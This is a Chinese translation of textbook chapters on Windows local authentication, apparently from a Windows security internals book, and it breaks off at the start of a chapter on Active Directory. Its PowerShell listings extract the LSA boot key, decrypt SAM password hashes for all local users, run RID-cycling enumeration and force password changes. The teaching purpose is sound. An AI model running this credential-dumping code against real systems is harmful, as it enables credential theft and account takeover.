LM 和 NT 哈希值并非以明文存储；LSA 使用多种加密算法（如 RC4 和高级加密标准 (AES)）对其进行混淆。让我们开发一些代码来提取用户的哈希值。

##### 提取启动密钥（Boot Key）

为了保护 SAM 和 SECURITY 中的敏感数据，Windows 使用从 SYSTEM 注册表配置单元派生的启动密钥（Boot Key）。安全研究资料中也常把它称为 LSA System Key 或 SysKey。这里的 SysKey 指启动密钥材料，**不是旧版的 SysKey.exe 工具**。启动密钥参与保护 SAM 中的密码加密密钥（PEK），也用于保护 SECURITY 配置单元中的部分 LSA Secret。

提取 NT 哈希的第一步是将系统密钥提取为可用的形式。代码清单 10-23 展示了一个示例。


```
PS> function Get-LsaSystemKey {
  ❶ $names = "JD", "Skew1", "GBG", "Data"
    $keybase = "NtKey:\MACHINE\SYSTEM\CurrentControlSet\Control\Lsa\"
    $key = $names | ForEach-Object {
        $key = Get-Item "$keybase\$_"
     ❷ $key.ClassName | ConvertFrom-HexDump
    }
  ❸ 8, 5, 4, 2, 11, 9, 13, 3, 0, 6, 1, 12, 14, 10, 15, 7 |
ForEach-Object {
        $key[$_]
    }
}
❹ PS> Get-LsaSystemKey | Out-HexDump
3E 98 06 D8 E3 C7 12 88 99 CF F4 1D 5E DE 7E 21
```

*代码清单 10-23：提取混淆后的 LSA 系统密钥*

该密钥以四个独立部分存储在 LSA 配置密钥中❶。为了增加一层混淆，这些部分并非以注册表值的形式存储；相反，它们是以十六进制文本字符串的形式存储在很少使用的注册表键类名值中。我们可以使用 `ClassName` 属性提取这些值，然后将其转换为字节❷。

随后，我们必须使用固定的排序方式对启动密钥的字节值进行置换，以生成最终密钥❸。我们可以运行 `Get-LsaSystemKey` PowerShell 命令来显示这些字节❹。请注意，该密钥的值是系统特定的，因此您看到的输出几乎肯定会有所不同。

在一些默认配置下，读取 SYSTEM 配置单元中用于派生启动密钥的部分信息，不一定需要管理员权限。但这并不意味着普通用户可以直接读取 SAM 或 SECURITY：这两个配置单元受到额外保护。只有当攻击者还拥有备份权限，或存在能够读取这些受保护配置单元的独立漏洞时，才可能收集完整材料并解密其中的账户验证数据。**单独获得启动密钥，不等于已经获得所有本地密码哈希或 LSA Secrets。**

##### 解密密码加密密钥

去混淆过程的下一步是使用系统密钥解密 *密码加密密钥（PEK）*。PEK 用于加密我们在代码清单 10-22中提取的用户哈希值。在代码清单 10-24中，我们定义了用于解密 PEK 的函数。

```
PS> function Unprotect-PasswordEncryptionKey {
  ❶ $key = Get-Item SEC:\SAM\SAM\Domains\Account
    $fval = $key["F"].Data

  ❷ $enctype = [BitConverter]::ToInt32($fval, 0x68)
    $endofs = [BitConverter]::ToInt32($fval, 0x6C) + 0x68
    $data = $fval[0x70..($endofs-1)]
  ❸ switch($enctype) {
        1 {Unprotect-PasswordEncryptionKeyRC4 -Data $data}
        2 {Unprotect-PasswordEncryptionKeyAES -Data $data}
        default {throw "Unknown password encryption format"}
    }
}
```

*代码清单 10-24：定义 Unprotect-PasswordEncryptionKey 解密函数*

首先，我们查询包含与 PEK 关联的数据的注册表值❶。接下来，我们在固定属性的注册表变量中偏移量 `0x68` 处找到加密的 PEK❷（请记住，此位置可能会改变）。第一个 32 位整数表示所使用的加密类型，即 RC4 或 AES128。第二个 32 位整数是尾部加密 PEK 的长度。我们提取数据，然后调用特定于算法的解密函数❸。

接下来展示 RC4 格式的兼容性解密路径。RC4 属于旧式存储格式；阅读现代系统时，应重点理解 PEK、启动密钥和记录中加密类型字段之间的关系，不必把 RC4 的固定常量当成当前部署的通用配置。代码清单 10-25 保留该分支，是为了说明解析器如何处理旧格式。

```
❶ PS> function Get-MD5Hash([byte[]]$Data) {
    $md5 = [System.Security.Cryptography.MD5]::Create()
    $md5.ComputeHash($Data)
}

PS> function Get-StringBytes([string]$String) {
    [System.Text.Encoding]::ASCII.GetBytes($String + "`0")
}

PS> function Compare-Bytes([byte[]]$Left, [byte[]]$Right) {
    [Convert]::ToBase64String($Left) -eq [Convert]::ToBase64String($Right)
}

❷ PS> function Unprotect-PasswordEncryptionKeyRC4([byte[]]$Data) {
  ❸ $syskey = Get-LsaSystemKey
    $qiv = Get-StringBytes '!@#$%^&*()qwertyUIOPAzxcvbnmQQQQQQQQQQQQ)(*@&%'
    $niv = Get-StringBytes '0123456789012345678901234567890123456789'
    $rc4_key = Get-MD5Hash -Data ($Data[0..15] + $qiv + $syskey + $niv)

  ❹ $decbuf = Unprotect-RC4 -Data $data -Offset 0x10 -Length 32 -Key $rc4_key
    $pek = $decbuf[0..15]
    $hash = $decbuf[16..31]

  ❺ $pek_hash = Get-MD5Hash -Data ($pek + $niv + $pek + $qiv)
    if (!(Compare-Bytes $hash $pek_hash)) {
       throw "Invalid password key for RC4."
    }

    $pek
}
```

*代码清单 10-25：使用 RC4 解密密码加密密钥*

我们首先为解密过程创建一些辅助函数，例如 `Get-MD5Hash`，它计算 MD5 哈希❶。然后我们开始解密❷。传递给 `Unprotect-PasswordEncryptionKeyRC4` 函数的 `$Data` 参数是从固定属性缓冲区中提取的值。

该函数构造一个长的二进制字符串，其中包含加密数据的前 16 个字节（一个 *初始化向量*，用于随机化加密数据），以及两个固定字符串和系统密钥❸。

然后使用 MD5 算法对该二进制字符串进行哈希处理，以生成用于 RC4 加密的密钥，我们使用该密钥解密加密数据的剩余 32 个字节❹。解密后的前 16 个字节是 PEK，后 16 个字节是用于验证解密是否正确的 MD5 哈希。我们检查哈希值❺以确保成功解密了 PEK。如果哈希值不正确，我们将抛出异常以指示失败。

在代码清单 10-26中，我们定义了使用 AES 解密 PEK 的函数。

```
❶ PS> function Unprotect-AES([byte[]]$Data, [byte[]]$IV, [byte[]]$Key) {
     $aes = [System.Security.Cryptography.Aes]::Create()
     $aes.Mode = "CBC"
     $aes.Padding = "PKCS7"
     $aes.Key = $Key
     $aes.IV = $IV
     $aes.CreateDecryptor().TransformFinalBlock($Data, 0, $Data.Length)
}

PS> function Unprotect-PasswordEncryptionKeyAES([byte[]]$Data) {
   ❷ $syskey = Get-LsaSystemKey
     $hash_len = [System.BitConverter]::ToInt32($Data, 0)
     $enc_len = [System.BitConverter]::ToInt32($Data, 4)
   ❸ $iv = $Data[0x8..0x17]
     $pek = Unprotect-AES -Key $syskey -IV $iv -Data $Data[0x18..(0x18+$enc_len-1)]

   ❹ $hash_ofs = 0x18+$enc_len
     $hash_data = $Data[$hash_ofs..($hash_ofs+$hash_len-1)]
     $hash = Unprotect-AES -Key $syskey -IV $iv -Data $hash_data

   ❺ $sha256 = [System.Security.Cryptography.SHA256]::Create()
     $pek_hash = $sha256.ComputeHash($pek)
     if (!(Compare-Bytes $hash $pek_hash)) {
         throw "Invalid password key for AES."
     }

     $pek
}
```

*代码清单 10-26：使用 AES 解密密码加密密钥*

我们首先定义一个函数，用于使用指定的密钥和初始化向量（IV）解密 AES 缓冲区❶。解密过程使用 AES 的密码块链接（CBC）模式，并采用 PKCS7 填充。我建议您查阅这些模式的工作原理，但它们的细节对于本次讨论并不重要；只需注意必须正确设置它们，否则解密过程将失败。

现在我们定义密码解密函数。用于 AES 的密钥是系统密钥❷，IV 是短头部之后数据的前 16 个字节❸，加密数据紧随其后。要解密的数据长度作为头部中的一个值存储。

与 RC4 一样，加密数据包含一个加密的哈希值，我们可以用它来验证解密是否成功。我们解密该值❹，然后生成 PEK 的 SHA256 哈希以进行验证❺。如果解密和验证成功，我们现在就拥有了一个解密后的 PEK。

在代码清单 10-27中，我们使用 `Unprotect-PasswordEncryptionKey` 函数来解密密码密钥。

```
PS> Unprotect-PasswordEncryptionKey | Out-HexDump
E1 59 B0 6A 50 D9 CA BE C7 EA 6D C5 76 C3 7A C5
```

*代码清单 10-27：测试密码加密密钥解密*

同样，实际生成的值在不同系统上会有所不同。另外请注意，无论用于存储的加密算法是什么，PEK 的大小始终为 16 字节。

##### 解密密码哈希

现在我们有了 PEK，就可以解密在 代码清单 10-22 中从用户对象提取的密码哈希了。代码清单 10-28 定义了用于解密密码哈希的函数。




```
PS> function Unprotect-PasswordHash([byte[]]$Key, [byte[]]$Data,
[int]$Rid, [int]$Type) {
    $enc_type = [BitConverter]::ToInt16($Data, 2)
    switch($enc_type) {
        1 {Unprotect-PasswordHashRC4 -Key $Key -Data $Data -Rid $Rid -Type $Type}
        2 {Unprotect-PasswordHashAES -Key $Key -Data $Data}
        default {throw "Unknown hash encryption format"}
    }
}
```


*代码清单 10-28：解密密码哈希*

Unprotect-PasswordHash 函数接受我们解密的 PEK、加密的哈希数据、用户的 RID 以及哈希类型作为参数。LM 哈希的 Type 值为 1，而 NT 哈希的 Type 值为 2。

哈希数据存储了加密类型；与 PEK 一样，支持的加密算法为 RC4 和 AES128。请注意，PEK 可能使用 RC4 加密，而密码哈希使用 AES 加密，反之亦然。允许混合使用加密类型，使得系统在用户更改密码时，可以将旧的哈希值从 RC4 迁移到 AES。

我们调用特定算法的解密函数来解密哈希。请注意，只有 RC4 解密函数需要我们传递 RID 和哈希类型；AES128 解密函数不需要这两个值。

我们首先在 代码清单 10-29 中实现 RC4 哈希解密。




```
PS> function Unprotect-PasswordHashRC4([byte[]]$Key, [byte[]]$Data,
[int]$Rid, [int]$Type) {
  ❶ if ($Data.Length -lt 0x14) {
        return @()
    }
  ❷ $iv = switch($Type) {
        1 {"LMPASSWORD"}
        2 {"NTPASSWORD"}
        3 {"LMPASSWORDHISTORY"}
        4 {"NTPASSWORDHISTORY"}
        5 {"MISCCREDDATA"}
    }
  ❸ $key_data = $Key + [BitConverter]::GetBytes($Rid) + (Get-StringBytes $iv)
    $rc4_key = Get-MD5Hash -Data $key_data
  ❹ Unprotect-RC4 -Key $rc4_key -Data $Data -Offset 4 -Length 16
}
```


*代码清单 10-29：使用 RC4 解密密码哈希*

我们首先检查数据的长度 ❶。如果长度小于 20 字节，我们假定哈希不存在。例如，在现代版本的 Windows 上，默认不存储 LM 哈希，因此尝试解密该哈希将返回一个空数组。

假设存在要解密的哈希，我们随后需要根据要解密的哈希类型构造一个 IV 字符串 ❷。除了 LM 和 NT 哈希之外，LSA 还可以解密其他几种哈希类型，例如密码历史记录，它存储以前的密码哈希，以防止用户改回旧密码。

我们通过将 PEK、字节形式的 RID 和 IV 字符串连接起来构建一个密钥，并使用它生成 MD5 哈希 ❸。然后我们使用这个新密钥最终解密密码哈希 ❹。

使用 AES 解密密码比使用 RC4 更简单，如 代码清单 10-30 所示。




```
PS> function Unprotect-PasswordHashAES([byte[]]$Key, [byte[]]$Data) {
  ❶ $length = [BitConverter]::ToInt32($Data, 4)
    if ($length -eq 0) {
        return @()
    }
  ❷ $IV = $Data[8..0x17]
    $value = $Data[0x18..($Data.Length-1)]
  ❸ Unprotect-AES -Key $Key -IV $IV -Data $value
}
```


*代码清单 10-30：使用 AES 解密密码哈希*

密码包含数据长度，我们用它来确定是否需要返回空缓冲区 ❶。然后我们可以从缓冲区中提取 IV ❷ 和加密值，并使用 PEK 解密该值 ❸。

代码清单 10-31 解密 LM 和 NT 哈希。




```
PS> $pek = Unprotect-PasswordEncryptionKey
PS> $lm_dec = Unprotect-PasswordHash -Key $pek -Data $lm -Rid 500 -Type 1
PS> $lm_dec | Out-HexDump
❶
PS> $nt_dec = Unprotect-PasswordHash -Key $pek -Data $nt -Rid 500 -Type 2
PS> $nt_dec | Out-HexDump
❷ 40 75 5C F0 7C B3 A7 17 46 34 D6 21 63 CE 7A DB
```


*代码清单 10-31：解密 LM 和 NT 哈希*

请注意，在此示例中没有 LM 哈希，因此解密过程返回一个空数组 ❶。然而，NT 哈希解密为一个 16 字节的值 ❷。

##### 去混淆密码哈希

我们现在有了一个解密的密码哈希，但为了检索原始哈希，还需要执行最后一步。密码哈希仍然使用数据加密标准（DES）算法加密。DES 是在系统密钥引入之前，原始 NT 版本中哈希的原始混淆机制。所有这些 RC4 和 AES 解密只是让我们回到了起点。

我们首先需要生成 DES 密钥来解密哈希值（代码清单 10-32）。




```
PS> function Get-UserDESKey([uint32]$Rid) {
     $ba = [System.BitConverter]::GetBytes($Rid)
     $key1 = ConvertTo-DESKey $ba[2], $ba[1], $ba[0], $ba[3], $ba[2], $ba[1], 
$ba[0]
     $key2 = ConvertTo-DESKey $ba[1], $ba[0], $ba[3], $ba[2], $ba[1], $ba[0], 
$ba[3]
    $key1, $key2
}

PS> function ConvertTo-DESKey([byte[]]$Key) {
     $k = [System.BitConverter]::ToUInt64($Key + 0, 0)
     for($i = 7; $i -ge 0; $i--) {
         $curr = ($k -shr ($i * 7)) -band 0x7F
         $b = $curr
         $b = $b -bxor ($b -shr 4)
         $b = $b -bxor ($b -shr 2)
         $b = $b -bxor ($b -shr 1)
         ($curr -shl 1) -bxor ($b -band 0x1) -bxor 1
     }
}
```


*代码清单 10-32：为 RID 生成 DES 密钥*

解密哈希的第一步是基于 RID 的值生成两个 64 位的 DES 密钥。在 代码清单 10-32 中，我们将 RID 解包为两个 56 位的数组，作为两个密钥的基础。然后，我们通过取数组的每 7 位并为每个字节计算一个奇偶校验位，将每个 56 位的数组扩展为 64 位。奇偶校验位设置在每个字节的最低有效位，以确保每个字节具有奇数个位。

有了这两个密钥，我们就可以完全解密哈希。首先我们需要一些函数，这些函数在 代码清单 10-33 中定义。




```
PS> function Unprotect-DES([byte[]]$Key, [byte[]]$Data, [int]$Offset) {
    $des = [Security.Cryptography.DES]::Create()
    $des.Key = $Key
    $des.Mode = "ECB"
    $des.Padding = "None"
    $des.CreateDecryptor().TransformFinalBlock($Data, $Offset, 8)
}

PS> function Unprotect-PasswordHashDES([byte[]]$Hash, [uint32]$Rid) {
    $keys = Get-UserDESKey -Rid $Rid
    (Unprotect-DES -Key $keys[0] -Data $Hash -Offset 0) +
    (Unprotect-DES -Key $keys[1] -Data $Hash -Offset 8)
}
```


*代码清单 10-33：使用 DES 解密密码哈希*

我们首先定义一个简单的DES解密函数。该算法使用DES在电子密码本（ECB）模式下运行，且不进行填充。接着，我们定义一个函数来解密哈希。第一个8字节块使用第一个密钥解密，第二个块使用第二个密钥解密。之后，我们将解密后的哈希拼接成一个16字节的结果。

最后，我们可以解密密码哈希并将其与真实值进行比较，如代码清单 10-34所示。



```
PS> Unprotect-PasswordHashDES -Hash $nt_dec -Rid 500 | Out-HexDump
51 1A 3B 26 2C B6 D9 32 0E 9E B8 43 15 8D 85 22

PS> Get-MD4Hash -String "adminpwd" | Out-HexDump
51 1A 3B 26 2C B6 D9 32 0E 9E B8 43 15 8D 85 22
```


*代码清单 10-34：验证NT哈希*

如果哈希被正确解密，我们应预期它与用户密码的MD4哈希匹配。在此例中，用户密码设置为*adminpwd*（我知道，这不够强）。解密后的NT哈希与生成的哈希完全匹配。

现在，让我们查看存储LSA策略的SECURITY数据库。我们不会在这个数据库上花费太多时间，因为我们可以使用本章前面描述的域策略远程服务直接提取其大部分信息。

#### 检查SECURITY数据库

LSA策略存储在SECURITY数据库注册表键中，位于*REGISTRY\MACHINE\SECURITY*。与SAM数据库注册表键一样，只有*SYSTEM*用户可以直接访问该键，但我们可以使用代码清单 10-21中的映射驱动器提供程序来检查其内容。

代码清单 10-35显示了SECURITY数据库注册表键的几个层级。请以管理员身份运行此命令。



```
PS> ls -Depth 1 -Recurse SEC:\SECURITY
❶ SECURITY\Cache                            Key
SECURITY\Policy                           Key
SECURITY\RXACT                            Key
❷ SECURITY\SAM                              Key
❸ SECURITY\Policy\Accounts                  Key
SECURITY\Policy\CompletedPrivilegeUpdates Key
SECURITY\Policy\DefQuota                  Key
SECURITY\Policy\Domains                   Key
SECURITY\Policy\LastPassCompleted         Key
SECURITY\Policy\PolAcDmN                  Key
SECURITY\Policy\PolAcDmS                  Key
❹ SECURITY\Policy\PolAdtEv                  Key
❺ SECURITY\Policy\PolAdtLg                  Key
SECURITY\Policy\PolDnDDN                  Key
SECURITY\Policy\PolDnDmG                  Key
SECURITY\Policy\PolDnTrN                  Key
SECURITY\Policy\PolEKList                 Key
SECURITY\Policy\PolMachineAccountR        Key
SECURITY\Policy\PolMachineAccountS        Key
SECURITY\Policy\PolOldSyskey              Key
SECURITY\Policy\PolPrDmN                  Key
SECURITY\Policy\PolPrDmS                  Key
SECURITY\Policy\PolRevision               Key
❻ SECURITY\Policy\SecDesc                   Key
❼ SECURITY\Policy\Secrets                   Key
```


*代码清单 10-35：列出SECURITY数据库注册表键的内容*

我们只讨论其中几个注册表键。*Cache* 键❶包含缓存域登录验证器（Cached Domain Logon Verifiers）。当域控制器不可达时，它们可用于验证域用户的离线交互式登录。**缓存验证器不能作为可直接传递给远程服务器的 NTLM 凭据**，它的用途是让用户在离线时仍能登录本机。我们将在第 12 章讨论交互式身份验证时介绍其用途。

*SAM*键❷是指向完整SAM数据库注册表键的链接，其内容已在代码清单 10-21中展示。此处存在该链接是为了方便使用。*Policy\Accounts*键❸用于存储策略的账户对象。*Policy*键还包含其他系统策略和配置；例如，*PolAdtEv*❹和*PolAdtLg*❺包含与系统审计策略相关的配置，我们在第9章中已分析过这些配置。

保护策略对象的安全描述符位于*Policy\SecDesc*键❻中。策略中的每个可安全对象都有一个类似的键来持久化安全描述符。

最后，*Policy\Secrets*键❼用于存储秘密对象。我们在代码清单 10-36中进一步探讨*Secrets*键的子项。您需要以管理员身份运行这些命令。



```
❶ PS> ls SEC:\SECURITY\Policy\Secrets
Name         TypeName
----         --------
$MACHINE.ACC Key
DPAPI_SYSTEM Key
NL$KM        Key

❷ PS> ls SEC:\SECURITY\Policy\Secrets\DPAPI_SYSTEM
Name     TypeName
----     --------
CupdTime Key
CurrVal  Key
OldVal   Key
OupdTime Key
SecDesc  Key

PS> $key = Get-Item SEC:\SECURITY\Policy\Secrets\DPAPI_SYSTEM\CurrVal
❸ PS> $key.DefaultValue.Data | Out-HexDump -ShowAll
          00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F  - 0123456789ABCDEF
-----------------------------------------------------------------------------
00000000: 00 00 00 01 5F 5D 25 70 36 13 17 41 92 57 5F 50  - ...._]%p6..A.W_P
00000010: 89 EA AA 35 03 00 00 00 00 00 00 00 DF D6 A4 60  - ...5...........`
00000020: 5B FB EE B2 04 04 1E A9 E9 5B FA 77 85 5E 57 07  - ........[.w.^W.
00000030: CC 2A 53 BF 2A 84 E0 88 86 B9 7A 55 E7 63 79 6C  - .*S.*.....zU.cyl
00000040: 8A 72 85 67 31 BD 52 3E 11 E0 49 A6 AE 9B BE B5  - .r.g1.R>..I.....
00000050: 21 15 F0 1D 75 C3 F8 CA 46 CC 4A 58 B3 9C 4F 1E  - !...u...F.JX..O.
00000060: D9 8B 61 6C A4 A0 77 18 F1 42 61 43 C6 12 CE 22  - ..al..w..BaC..."
00000070: 03 EC 80 1B 51 07 F7 16 50 CD 04 71              - ....Q...P..q
```


*代码清单 10-36：枚举* SECURITY\Policy\Secrets *键的子项*

[代码清单 10-36列出了*Secrets*键的子键❶。每个子键的名称是使用域策略远程服务打开秘密时使用的字符串。例如，我们可以在输出中看到在代码清单 10-17中访问的*DPAPI_SYSTEM*秘密。

当我们检查该键的值❷时，会发现其当前值和旧值及时间戳，以及秘密对象的安全描述符。秘密的内容存储为键中的默认值，因此我们可以将其显示为十六进制❸。您可能会注意到，秘密的值与我们通过域策略远程服务转储的值不同。与用户对象数据一样，LSA会尝试混淆注册表中的值，以防止内容被轻易泄露。系统密钥被使用，但采用了不同的算法；我不会进一步深入探讨其细节。

### 实际示例

让我们通过一些示例来演示如何利用本章介绍的各种命令进行安全研究或系统分析。

#### RID 循环枚举

在“名称查找与映射”一节中，我提到了一种名为 RID 循环枚举的攻击，它利用域策略远程服务来发现计算机上的用户和组，而无需访问SAM远程服务。在代码清单 10-37中，我们使用本章介绍的一些命令来执行此攻击。




```
PS> function Get-SidNames {
     param(
      ❶ [string]$Server,
         [string]$Domain,
         [int]$MinRid = 500,
         [int]$MaxRid = 1499
     )
     if ("" -eq $Domain) {
        $Domain = $Server
     }
❷ Use-NtObject($policy = Get-LsaPolicy -SystemName $Server -Access 
LookupNames) {
     ❸ $domain_sid = Get-LsaSid $policy "$Domain\" 
     ❹ $sids = $MinRid..$MaxRid | ForEach-Object {
           Get-NtSid -BaseSid $domain_sid -RelativeIdentifier $_
       }
     ❺ Get-LsaName -Policy $policy -Sid $sids | Where-Object NameUse 
-ne "Unknown" 
    }
}

❻ PS> Get-SidNames -Server "CINNABAR" | Select-Object QualifiedName, Sddl
QualifiedName               Sddl
-------------               ----
CINNABAR\Administrator      S-1-5-21-2182728098-2243322206-2265510368-500
CINNABAR\Guest              S-1-5-21-2182728098-2243322206-2265510368-501
CINNABAR\DefaultAccount     S-1-5-21-2182728098-2243322206-2265510368-503
CINNABAR\WDAGUtilityAccount S-1-5-21-2182728098-2243322206-2265510368-504
CINNABAR\None               S-1-5-21-2182728098-2243322206-2265510368-513
CINNABAR\LocalAdmin         S-1-5-21-2182728098-2243322206-2265510368-1000
```


*代码清单 10-37：一个简单的RID循环枚举实现*

首先，我们定义执行RID循环枚举攻击的函数。我们需要四个参数❶：要枚举的服务器、要枚举的服务器中的域，以及要检查的最小和最大RID值。查找过程一次只能请求1,000个SID，因此我们设置一个默认范围，从500到1499（包含），这应该覆盖用户账户和组使用的RID范围。

接下来，我们打开策略对象并请求LookupNames访问权限❷。我们需要通过域的简单名称来查找其SID❸。有了域SID，我们就可以为每个要暴力枚举的RID创建相对SID，并查找它们的名称❹。如果返回对象的NameUse属性设置为Unknown，则该SID未映射到用户名❺。通过检查此属性，我们可以从枚举结果中过滤掉无效用户。

最后，我们在本地域网络上的另一台系统上测试此函数❻。你需要能够对服务器进行身份验证才能执行攻击。在加入域的系统上，这应该是理所当然的。但是，如果你的机器是独立系统，攻击可能会因缺少身份验证凭据而失败。

#### 强制更改用户密码

在SAM数据库的用户对象讨论中，我提到如果调用者在用户对象上获得ForcePasswordChange访问权限，他们就可以强制更改用户的密码。代码清单 10-38展示了如何使用本章描述的命令来实现这一点。




```
PS> function Get-UserObject([string]$Server, [string]$User) {
     Use-NtObject($sam = Connect-SamServer -ServerName $Server) {
         Use-NtObject($domain = Get-SamDomain -Server $sam -User) {
             Get-SamUser -Domain $domain -Name $User -Access ForcePasswordChange
          }
      }
}

PS> function Set-UserPassword([string]$Server, [string]$User, [bool]$Expired) {
     Use-NtObject($user_obj = Get-UserObject $Server $User) {
         $pwd = Read-Host -AsSecureString -Prompt "New Password"
         $user_obj.SetPassword($pwd, $Expired)
     }
}
```


*代码清单 10-38：通过SAM远程服务强制更改用户密码*

我们首先定义一个辅助函数，用于在指定服务器上打开用户对象。我们使用User参数打开用户域，并显式请求ForcePasswordChange访问权限，如果未授予该权限，将生成拒绝访问的错误。

然后，我们定义一个设置密码的函数。我们将从控制台读取密码，因为它需要采用安全字符串格式。Expired参数将密码标记为需要在用户下次身份验证时更改。从控制台读取密码后，我们在用户对象上调用SetPassword函数。

我们可以通过以管理员身份运行代码清单 10-39中的脚本来测试密码设置函数。




```
PS> Set-UserPassword -Server $env:COMPUTERNAME "user"
New Password: *********
```


*代码清单 10-39：在当前计算机上设置用户密码*

要获得ForcePasswordChange访问权限，你需要是目标计算机上的管理员。在这种情况下，我们以本地管理员身份运行。但是，如果你想更改远程用户的密码，则需要以远程计算机上的管理员身份进行身份验证。

#### 提取所有本地用户哈希

在“通过注册表访问 SAM 数据库”一节中，我们定义了从 SAM 数据库解密用户密码哈希的函数。要以管理员身份自动使用这些函数解密所有本地用户的密码，请运行代码清单 10-40。




```
❶ PS> function Get-PasswordHash {
    param(
        [byte[]]$Pek,
        $Key,
        $Rid,
        [switch]$LmHash
    )
    $index = 14
    $type = 2
    if ($LmHash) {
        $index = 13
        $type = 1
    }
    $hash_enc = Get-VariableAttribute $key -Index $Index
    if ($null -eq $hash_enc) {
        return @()
    }
    $hash_dec = Unprotect-PasswordHash -Key $Pek -Data $hash_enc -Rid $Rid
-Type $type
    if ($hash_dec.Length -gt 0) {
        Unprotect-PasswordHashDES -Hash $hash_dec -Rid $Rid
    }
}

❷ PS> function Get-UserHashes {
    param(
        [Parameter(Mandatory)]
        [byte[]]$Pek,
        [Parameter(Mandatory, ValueFromPipeline)]
        $Key
    )

    PROCESS {
        try {
            if ($null -eq $Key["V"]) {
                return
            }
            $rid = [int]::Parse($Key.Name, "HexNumber")
            $name = Get-VariableAttribute $key -Index 1

            [PSCustomObject]@{
                Name=[System.Text.Encoding]::Unicode.GetString($name)
                LmHash = Get-PasswordHash $Pek $key $rid -LmHash
                NtHash = Get-PasswordHash $Pek $key $rid
                Rid = $rid
            }
        } catch {
            Write-Error $_
        }
    }
}

❸ PS> $pek = Unprotect-PasswordEncryptionKey
❹ PS> ls "SEC:\SAM\SAM\Domains\Account\Users" | Get-UserHashes $pek
Name               LmHash NtHash                  Rid
----               ------ ------                  ---
Administrator                                     500
Guest                                             501
DefaultAccount                                    503
WDAGUtilityAccount        {125, 218, 222, 22...}  504
admin                     {81, 26, 59, 38...}     1001
```


*代码清单 10-40：解密所有本地用户的密码哈希*

我们首先定义一个函数，用于从用户的注册表项中解密单个密码哈希❶。我们根据LmHash参数选择要提取的哈希，该参数会更改RC4密钥的索引和类型。然后，我们从Get-UserHashes函数❷中调用此函数，该函数提取其他信息（如用户名）并构建自定义对象。

要使用Get-UserHashes函数，我们首先解密密码加密密钥❸，然后枚举注册表中的用户账户并将其通过管道传递给该函数❹。从输出中可以看出，只有两个用户具有NT密码哈希，并且没有用户配置了LM哈希。

参考：[Passwords technical overview](https://learn.microsoft.com/en-us/windows-server/security/kerberos/passwords-technical-overview)、[NTLM user authentication](https://learn.microsoft.com/en-us/troubleshoot/windows-server/windows-security/ntlm-user-authentication)、[Authentication Packages](https://learn.microsoft.com/en-us/windows/win32/secauthn/authentication-packages)、[Credentials Processes in Windows Authentication](https://learn.microsoft.com/en-us/windows-server/security/windows-authentication/credentials-processes-in-windows-authentication)、[SecureString class](https://learn.microsoft.com/en-us/dotnet/api/system.security.securestring)、[Credential Guard](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/credential-guard)。

### 总结

本章从Windows域身份验证的讨论开始。我们探讨了不同层次的复杂性，从独立计算机上的本地域开始，逐步深入到网络域和林。每个复杂性层次都有相应的配置，可以通过访问这些配置来确定身份验证域中可用的用户和/或组。

接下来，我们检查了各种内置的PowerShell命令，用于检查本地系统上的身份验证配置。例如，`Get-LocalUser`命令会列出所有已注册的用户，以及他们是否已启用。我们还了解了如何添加新用户和组。

然后，我们研究了LSA策略，该策略用于配置各种安全属性（如第9章中所述的审计策略）、用户被分配的特权以及用户可以执行的身份验证类型。

接着，我们探讨了如何在本地或远程系统上通过SAM远程服务和域策略服务网络协议来访问配置。如您所见，我们通常认为的组在内部被称为别名。

本章最后，我们深入探讨了身份验证配置如何存储在注册表中，以及如何对其进行基本检查。我们还看了一个如何从注册表中提取用户哈希密码的示例。

在下一章中，我们将类似地探讨身份验证配置如何存储在Active Directory配置中，这比本地配置的情况要复杂得多。

## 第 11 章 Active Directory

上一章介绍了本地域中的身份验证配置。本章将转向企业网络域，说明 Active Directory 如何存储域中的用户和组配置。我们会先使用 PowerShell 检查域配置，并枚举其中的信任关系、用户和组；随后再分析 Active Directory 的内部结构，以及如何通过网络访问目录中的原始信息。

了解 Active Directory 的结构后，我们还会进一步考察 Windows 如何控制对这些信息的读取和修改。与 Windows 的许多其他组件一样，Active Directory 使用安全描述符定义访问权限，并据此允许或拒绝访问。

### Active Directory 简史

在 Windows 2000 之前，企业网络域中的用户配置保存在域控制器的 SAM 数据库中。域控制器通过 Netlogon 协议对用户进行身份验证，该协议使用基于 MD4 的密码哈希。要修改 SAM 数据库，可以使用上一章介绍的 SAM 远程服务。管理员可以通过该服务在域控制器上添加或删除用户和组。

Windows 2000 引入 Active Directory 目录服务与 Kerberos 域认证体系，改变了域账户存储及网络身份验证模型。Netlogon 仍然承担域控制器定位、机器安全通道、适用的传递认证等任务。Kerberos 与 Netlogon 不是简单的新旧协议替代关系，它们在现代域环境中有不同职责。

与 SAM 数据库相比，Active Directory 具有更强的可扩展性，能够存储任意类型的数据。例如，管理员可以在用户配置中保存表示其安全级别的附加信息，应用程序在决定是否授予资源访问权限时可以检查这些信息。Active Directory 还提供了更细粒度的安全控制，使管理员能够更方便地将目录中的部分管理职责委派给不同用户。

Active Directory 数据库存储在域控制器本地，网络中的计算机可以通过轻量级目录访问协议（Lightweight Directory Access Protocol，LDAP）访问它。LDAP 通过 TCP/IP 网络连接提供服务，通常使用 TCP 389 端口。LDAP 源自更复杂的目录访问协议（Directory Access Protocol，DAP），后者是 X.500 目录服务规范的一部分。如果你熟悉用于在安全网站中交换公钥信息的 X.509 证书格式，那么 X.500 中的一些概念可能会让你感到熟悉。


### 探索 Active Directory 域与 PowerShell

让我们从域配置的高层概览开始探索 Active Directory。图 11-1 展示了一个示例林（当然，你的配置可能有所不同）。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure11-1.webp)

图 11-1：一个 Windows 林示例

为了探索这个林，我们将运行各种 PowerShell 命令来枚举其域、用户、组和设备。如果你想跟着操作，可以在附录 A 中找到类似域配置的设置说明。

#### 远程服务器管理工具

我们可以通过 PowerShell 的 ActiveDirectory 模块与 Active Directory 服务器交互，该模块随可选的远程服务器管理工具（RSAT）Windows 功能一起提供。默认情况下，只有域控制器安装了 RSAT，因为这些命令是为管理目录而设计的（并非每个客户端系统都需要执行此操作）。

因此，在运行本章的示例脚本之前，你可能需要安装 RSAT。如果你运行的是 Windows 10 版本 1809 之前的 Windows 版本，则必须从 Microsoft 网站下载 RSAT。如果你使用的是较新版本的 Windows，可以通过在管理员 PowerShell 控制台中运行代码清单 11-1 中的命令来安装 RSAT。




```
PS> $cap_name = Get-WindowsCapability -Online |
